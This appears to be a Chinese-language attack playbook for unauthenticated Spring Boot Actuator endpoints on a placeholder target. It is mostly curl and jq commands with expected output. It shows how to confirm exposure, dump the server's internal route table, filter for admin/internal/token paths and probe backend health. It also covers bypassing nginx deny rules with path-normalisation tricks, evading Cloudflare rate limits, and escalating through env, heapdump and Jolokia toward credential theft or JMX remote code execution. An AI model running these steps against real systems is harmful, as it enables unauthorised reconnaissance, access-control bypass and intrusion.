# Spring Boot Actuator 未授权暴露 —— 全量接口清单 + 后端依赖状态泄露

## 前置条件
- 目标为 Spring Boot（2.x / 3.x），management 端点挂在**业务同域默认路径** `/actuator` 下。
- 未配 Spring Security 拦截、nginx 也没 deny `/actuator`；即 management.endpoints.web.exposure.include 至少含 health/metrics。
- 前置 CDN / WAF（本例为 Cloudflare）不拦 `/actuator/*`，普通 GET 即可；无需 Cookie / Token / 自定义头。
- 本机有 TUN / fake-IP / 全局代理时：curl 一律 `--noproxy '*'`，必要时 `-k`。

## 三步复现

T=https://<TARGET_HOST>

### 1) 探端点族（定生死）
```bash
curl -sS --noproxy '*' -k -D - -H 'Accept: application/json' "$T/actuator"
```
期望：
```
HTTP/1.1 200 OK
{"_links":{"self":{"href":".../actuator"},"info":{...},"health":{...},"metrics":{...}}}
```
- 200 + `_links` 结构 = actuator 暴露。
- 401/403、`{"code":401,...}` 这类应用统一鉴权体、或 200 的大体积 HTML（SPA 首页兜底）= **未命中，退出**。
- 只有 `{"_links":{"self":...}}` = 端点全关，无价值。

### 2) 拿全量内部接口清单（本条核心增量）
```bash
curl -sS --noproxy '*' -k "$T/actuator/metrics/http.server.requests"
```
期望：`name == "http.server.requests"`，`availableTags` 中 `tag == "uri"` 的 `values` 是一个 URI 模板数组。

提取：
```bash
curl -sS --noproxy '*' -k "$T/actuator/metrics/http.server.requests" \
  | jq -r '.availableTags[] | select(.tag=="uri") | .values[]' | sort -u > urls.txt

# 高价值筛选
grep -Ei 'admin|worker|internal|manage|system|upload|export|token|config|debug|actuator' urls.txt

# 排掉静态资源 / 前端资源
grep -Ev '\.(js|css|png|ico|html|svg|woff2?)$|^/(assets|static)/' urls.txt
```
要点：
- 每个 value 都是 Spring MVC 实际注册过的 handler pattern（已归一化成 `/x/{id}`），等价于服务端路由表。
- **往往包含前端 bundle / swagger 里没有的路径**（服务端侧独立暴露的 worker、internal、admin 接口）——这是本条最大价值，前端逆向拿不到的路由在这里能拿到。
- 如果 `/actuator/mappings` 也开着，优先用它（更全，含所有 handler 与 filter 定义）。

### 3) 后端依赖健康状态
```bash
curl -sS --noproxy '*' -k "$T/api/v1/system/ready"
```
期望：
```json
{"code":0,"message":"ok","data":{"mysql":"up","redis":"up"}}
```
- 说明后端为 MySQL + Redis 架构；同时说明该 ready 探针本身也是未授权的（应用自定义接口，不在 actuator 下）。
- 只泄露存活状态，不含连接串——不要据此直接下"Redis 未授权/MySQL 弱口令"的结论，需另行验证。

## 常见失败原因
1. **403/404 + nginx 兜底页**：nginx location deny `/actuator`。可试 `/actuator/`、`//actuator`、`/..;/actuator`（`--path-as-is`）做归一化绕过。
2. **200 但 body 是 SPA index.html**：前端 catch-all 抢了路由，说明该 vhost/path 下没有 actuator 根。试独立 management 端口（8081/9001/8080）、改名 base-path（`/manage/actuator`）、或换 vhost/源站 IP + Host 头。
3. **`/actuator/metrics` 200 但无 uri tag**：只开了 health/info，或 `management.metrics.enable.http.server.requests=false`。
4. **401 + WWW-Authenticate**：配了 Spring Security，需凭据，转去打业务面。
5. 高频并发容易触发 Cloudflare challenge —— 串行、间隔 ≥1s。

## 后续利用方向
- 把 urls.txt 直接灌进未授权/越权扫描器：**只读 GET 优先**，排除 delete/update/upload/bet/claim 等改状态路径。
- 重点看 `/api/worker/**`、`/api/internal/**`、`/api/admin/**` 这类非前端入口——通常缺少网关层鉴权。
- `/actuator/env`、`/heapdump`、`/jolokia`、`/loggers`、`/threaddump`、`/mappings` 若同时开放 → 直接升级（配置凭据、堆转储、JMX RCE）。

## 注意
- 全程只读 GET，不对业务接口做写操作。
- 结论只认 actuator 自身的 `_links` / `http.server.requests` 结构，别把 WAF 或 SPA 兜底页当暴露。